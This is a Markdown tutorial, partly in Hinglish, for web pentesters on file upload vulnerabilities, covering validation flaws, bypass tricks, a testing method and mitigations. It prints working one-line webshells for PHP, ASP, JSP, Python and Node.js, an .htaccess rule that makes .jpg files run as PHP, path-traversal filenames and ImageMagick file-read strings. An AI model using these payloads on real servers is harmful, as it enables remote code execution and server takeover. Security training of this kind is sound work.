# File Upload Vulnerabilities: Beginner to Advanced (For Cybersecurity Engineers & Web Pentesters)

> **Note:** Yeh document File Upload vulnerabilities ko beginner level se lekar advanced cybersecurity, exploitation, aur web pentesting level tak cover karta hai. Har concept, upload mechanisms, extension/MIME validation flaws, webshells, bypass techniques, path traversal in uploads, ImageMagick/PDF risks, race conditions, cloud storage uploads, aur mitigation isi Markdown file ke andar explain kiya gaya hai.

---

## 1. What is a File Upload Vulnerability? (Beginner)

A **File Upload Vulnerability** occurs when a web application allows users to upload files to the server without properly validating the file's content, type, size, or destination—allowing attackers to upload malicious files (e.g., webshells, malware, HTML phishing pages) or overwrite sensitive files.

**Simple Example:**
- Application lets users upload profile pictures.
- Attacker uploads `shell.php` containing `<?php system($_GET['cmd']); ?>`.
- If the uploaded file is accessible via web server and PHP is executed, attacker gains RCE.

**Why it matters in Cybersecurity & Pentesting:**
- Directly leads to Remote Code Execution (RCE) via webshell upload.
- Can lead to stored XSS via HTML/SVG uploads.
- Can overwrite config files, .htaccess, or other sensitive files.
- Can bypass authentication or expose internal files via path traversal.
- Cloud uploads (S3, GCS) may expose buckets or signed URLs.

**Hinglish:** File upload vulnerability tab hoti hai jab application user ke uploaded file ko bina proper validation ke server pe save kar deta hai. Attacker webshell ya malicious file upload karke server pe control le sakta hai.

---

## 2. Why File Uploads Are Risky

- **Content execution:** Web servers (PHP, JSP, ASPX, Python CGI) may execute uploaded scripts if extension is processed.
- **Static serving:** Uploaded files may be served directly, enabling stored XSS (HTML/SVG) or phishing.
- **Storage abuse:** Unrestricted uploads can fill disk (DoS) or abuse storage costs.
- **Metadata processing:** Image/PDF libraries may be vulnerable (ImageMagick, Ghostscript).
- **Path control:** User-controlled filenames may allow directory traversal.
- **Access control:** Files may be served to other users or unauthenticated users.

---

## 3. Common File Upload Contexts

- Profile picture / avatar upload
- Document upload (PDF, DOCX, images)
- Resume/CV upload
- Import features (CSV, XML, JSON)
- Media upload (videos, audio)
- Theme/plugin upload in CMS/admin panels
- API file upload endpoints (multipart/form-data)
- Cloud storage direct uploads (S3 presigned URLs)

---

## 4. File Upload Validation Mechanisms (and Their Flaws)

### 4.1 Client-Side Validation
- JavaScript checks extension/MIME/size before upload.
- **Bypass:** Intercept and modify request; client-side validation is not security.

### 4.2 Extension Checks
- Blacklist (e.g., block `.php`, `.exe`) or allowlist (e.g., only `.jpg`, `.png`).
- **Flaws:** Blacklist bypass with alternate extensions (`.php5`, `.phtml`, `.php.jpg`, `.pHp`), double extensions (`shell.php.jpg`), trailing dots/spaces, null bytes.
- **Allowlist bypass:** Content-Type/MIME spoofing, polyglot files.

### 4.3 MIME / Content-Type Validation
- Checks `Content-Type` header (e.g., `image/jpeg`).
- **Bypass:** Modify `Content-Type` in request; content and extension may mismatch.

### 4.4 Magic Byte / File Signature Checks
- Validates file header bytes (e.g., JPEG `FF D8 FF`).
- **Bypass:** Polyglot files (valid image header + embedded PHP), prepend magic bytes to webshell.

### 4.5 Content Inspection / Antivirus
- Scans file content for malicious patterns.
- **Bypass:** Obfuscation, encoding, splitting payloads, using less-scanned file types.

### 4.6 Filename Sanitization
- Strips path, randomizes names, restricts characters.
- **Flaws:** Path traversal in filename, race conditions, double URL encoding, null bytes.

### 4.7 Storage Location & Execution
- Uploads stored outside webroot or served via download script.
- Safer design, but still check for misconfiguration (e.g., path traversal in download script).

---

## 5. File Upload Exploitation Techniques

### 5.1 Webshell Upload
- Upload server-side script with command execution (PHP, JSP, ASPX, Python).
- Access uploaded file via web URL.
- Common minimal webshell (PHP):
```php
<?php system($_GET['cmd']); ?>
```
- Execution depends on server config (e.g., PHP enabled for that extension/directory).

### 5.2 Extension Bypass
- Alternate extensions: `.php5`, `.phtml`, `.php7`, `.phar`, `.inc`, `.htaccess`
- Double extensions: `shell.php.jpg`, `shell.jpg.php`
- Case variation: `.pHp`, `.PhP`
- Trailing characters: `shell.php.`, `shell.php%00.jpg`, `shell.php;`
- Special extensions: `.htaccess`, `.user.ini` (Apache/PHP)
- Server-specific: `.jsp`, `.jspx`, `.asp`, `.aspx`, `.ashx`, `.asmx`, `.cer`, `.asa`, `.cdx`
- Python: `.py`, `.pyc`, `.wsgi`
- Node.js: `.js` (if served/executed unsafely)
- Config files: `web.config` (IIS)

### 5.3 Content-Type Manipulation
- Change `Content-Type: image/jpeg` while filename is `shell.php`.
- Some apps check only header, not content.

### 5.4 Magic Byte / Polyglot
- Prepend valid image header bytes to webshell:
```text
FF D8 FF E0 ... <?php system($_GET['cmd']); ?>
```
- GIF89a header + PHP code (GIFAR / polyglot).
- PDF + PHP polyglot.
- Validate with image parsers that may ignore trailing code.

### 5.5 Filename Manipulation
- **Path traversal in filename:** `../../var/www/html/shell.php` (if server doesn't sanitize).
- **Null byte injection:** `shell.php%00.jpg` (old PHP/Java).
- **Double URL encoding:** `%252e%252e%252f`.
- **Unicode normalization bypasses:** fullwidth dots/slashes.
- **Semicolon/colon:** `shell.php;.jpg` (IIS-specific).

### 5.6 Stored XSS via Uploads
- Upload HTML/SVG files with embedded scripts; served and rendered by browsers.
- SVG with `<script>` or event handlers.
- HTML file served inline or downloaded; check `Content-Disposition` and `Content-Type`.

### 5.7 XXE via XML Uploads
- Upload XML with external entities if server parses XML.

### 5.8 ImageTragick / ImageMagick / Ghostscript
- Malformed image/PDF files exploiting ImageMagick or Ghostscript libraries (e.g., `MVG`, `EPHEMERAL`, `label:@/etc/passwd`).
- Sandbox escapes and file read/RCE.

### 5.9 PDF Upload Risks
- Server-side PDF processing may execute scripts (JavaScript in PDF), or generate previews via vulnerable libraries.

### 5.10 Archive Upload (Zip Slip)
- Upload ZIP with entries containing `../` paths → arbitrary file write.
- Symlink entries in archives.

### 5.11 Race Conditions
- Upload file, trigger processing, then replace/modify before validation or serving.
- TOCTOU in temporary file handling.

### 5.12 Cloud Storage Uploads
- Direct S3/GCS presigned URLs may allow arbitrary content or overwrite.
- Signed URLs may leak; misconfigured bucket ACLs.
- Filename/path traversal in object keys.

---

## 6. File Upload Testing Methodology

### 6.1 Step 1 - Identify Upload Functionality
- Forms, APIs, direct multipart endpoints, cloud upload flows.
- Note allowed file types, size limits, storage paths, and download URLs.

### 6.2 Step 2 - Test Legitimate Upload
- Upload normal valid file; observe response, storage path, URL, access permissions.
- Note download endpoint behavior.

### 6.3 Step 3 - Test Extension / MIME / Content Validations
- Rename file to alternate extension; change Content-Type; prepend magic bytes.
- Observe whether file accepted, stored, and accessible.

### 6.4 Step 4 - Test Filename Handling
- Try path traversal in filename; null bytes; special characters; double extensions.
- Check if filename is sanitized or stored verbatim.

### 6.5 Step 5 - Test Execution
- Upload benign script/HTML; access uploaded URL; check if executed or served as static.
- Test server-specific execution extensions.

### 6.6 Step 6 - Test Post-Upload Processing
- Check if server processes images/PDFs; observe errors or side effects.
- Test ImageMagick/Ghostscript-specific payloads in lab.

### 6.7 Step 7 - Test Cloud / Storage
- Check bucket permissions, signed URL behavior, object key manipulation.

### 6.8 Step 8 - Assess Impact
- RCE, stored XSS, file overwrite, data exposure, DoS (storage abuse).
- Document with safe PoCs only.

---

## 7. Advanced Bypass Techniques

### 7.1 Content-Type & Magic Bytes
- Spoof `Content-Type` headers.
- Prepend magic bytes to payload; test both valid image and webshell.

### 7.2 Extension Tricks
- Use server/version-specific alternate extensions.
- Use `.htaccess` to map new extensions to PHP:
```apache
AddType application/x-httpd-php .jpg
```
- `web.config` for IIS.
- `.user.ini` for PHP config.

### 7.3 Null Byte & Encoding
- Null byte injection (deprecated in modern runtimes but check legacy).
- Double URL encoding, Unicode normalization.

### 7.4 Filename Sanitization Bypass
- Path traversal with encoded separators.
- Overlong UTF-8 encoding.
- Trailing dots/spaces (Windows strips trailing dots).

### 7.5 Polyglot Files
- JPEG + PHP, GIF + PHP, PDF + PHP.
- ZIP + JPEG.
- Use tools like `gifsicle`, `exiftool` to embed payloads in metadata or trailing data.

### 7.6 Archive Attacks
- Zip Slip (path traversal in zip entries).
- Symlink entries pointing to sensitive files.
- Tar archive tricks.

### 7.7 ImageMagick / Ghostscript Payloads
- MVG files (`push graphic-context`, `image over`, `url(...)`).
- EPS/PS payloads for Ghostscript.
- `EPHEMERAL:` / `MSL:` protocols for file read/write.

### 7.8 Server-Side Include (SSI)
- Upload `.shtml`/`.shtm` files with SSI directives if enabled.

### 7.9 Parser Differential Attacks
- Upload file accepted by validator but interpreted differently by web server or downstream processor.

---

## 8. Webshell Types & Payloads (Authorized Testing Only)

### 8.1 PHP
```php
<?php system($_GET['cmd']); ?>
<?php echo shell_exec($_GET['cmd']); ?>
<?php passthru($_REQUEST['cmd']); ?>
```

### 8.2 ASP / ASP.NET
```asp
<% eval request("cmd") %>
```
```aspx
<%@ Page Language="C#" %><% System.Diagnostics.Process.Start(Request["cmd"]); %>
```

### 8.3 JSP
```jsp
<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>
```

### 8.4 Python (if served via CGI/WSGI)
```python
import os; os.system(request.args.get('cmd'))
```

### 8.5 Node.js (if executed unsafely)
```javascript
require('child_process').exec(req.query.cmd)
```

**Note:** Use minimal benign payloads (`whoami`, `id`) for PoC; avoid destructive commands. Ensure authorized scope.

---

## 9. Bypassing Common Defenses

### 9.1 Blacklist Bypass
- Alternate extensions, case variation, double extensions, trailing dots/spaces.
- Special files (`.htaccess`, `web.config`).

### 9.2 Allowlist Bypass
- If allowlist is strict (e.g., only `.jpg`), look for image processing vulnerabilities, polyglots, or upload to alternate endpoints.
- Check if filename is stored and later used in shell/command (second-order).

### 9.3 Content Scanning Bypass
- Obfuscate payloads (base64, chunked), use polyglots, hide code in metadata.
- Use less-scanned file formats (SVG, PDF, archive).

### 9.4 WAF Bypass
- Encoding, chunked upload, parameter pollution, alternate endpoints.

---

## 10. False Positives & Verification

- **File stored but not executable:** Verify server config; `.php` may be served as text if PHP not enabled in directory.
- **Sanitized filename:** Path traversal may be stripped; verify stored path.
- **MIME validation robust:** If content and magic bytes validated, polyglots may still be needed.
- **Stored XSS:** Check `Content-Disposition`, `Content-Type`, and CSP before claiming.
- **Cloud uploads:** Verify bucket permissions and signed URL scope.

---

## 11. Defense & Mitigation (For Reporting/Remediation)

- **Allowlist file types and extensions:** Strictly allow only required types.
- **Validate content and magic bytes:** Check file signatures and parse with safe libraries.
- **Rename files server-side:** Generate random filenames; strip user-supplied names.
- **Store outside webroot:** Serve via download script with proper headers.
- **Disable execution in upload directory:** Configure server to not execute scripts in upload folders.
- **Content-Disposition: attachment:** For user-uploaded files served to others.
- **Antivirus / content scanning:** Scan uploads for malware.
- **Size limits and quotas:** Prevent storage abuse.
- **Image processing safely:** Use updated libraries and sandboxed processors; disable risky delegates.
- **Access control:** Ensure uploaded files are not publicly accessible unless intended.
- **WAF:** Rule-based filtering (defense in depth, not sole control).
- **Cloud storage:** Configure buckets privately; validate signed URLs; restrict object keys.

---

## 12. File Upload Testing Checklist (For Web Pentesters)

- [ ] Scope and permitted testing confirmed.
- [ ] All upload endpoints identified (forms, APIs, cloud uploads).
- [ ] Legitimate upload tested; storage path and access URL noted.
- [ ] Client-side validation bypass tested (intercept/modify).
- [ ] Extension validation tested (allowlist/blacklist bypass attempts).
- [ ] Content-Type and magic bytes validation tested.
- [ ] Filename handling tested (path traversal, null bytes, double extensions).
- [ ] Server-side execution tested with benign PoC.
- [ ] Stored XSS tested via HTML/SVG uploads.
- [ ] Post-upload processing tested (image/PDF/archive) in lab.
- [ ] Cloud/storage permissions and signed URL behavior tested.
- [ ] Race conditions and TOCTOU tested where relevant.
- [ ] Impact assessed (RCE, XSS, file overwrite, data exposure).
- [ ] False positives filtered and confidence assigned.
- [ ] Findings documented with payloads, evidence, and remediation.

---

## 13. Tools & Practice Labs

| Category | Tools / Resources |
| :--- | :--- |
| Intercept/Proxy | Burp Suite, OWASP ZAP |
| Payload crafting | Custom scripts, `exiftool`, `gifsicle` |
| Webshells | Minimal benign webshells (authorized only) |
| Image processing tests | ImageMagick, Ghostscript (lab) |
| Archive testing | Zip/Tar tools, Zip Slip PoCs |
| Labs | PortSwigger Web Security Academy (File Upload labs), HackTheBox, TryHackMe, PentesterLab, DVWA |

---

## 14. Final Note

File Upload vulnerabilities are about trust—applications trust user-supplied files far too often. Whether it's a webshell, stored XSS, or a library-specific exploit, the root cause is insufficient validation and unsafe storage/serving. Always test with benign PoCs, respect scope, and document clear evidence.
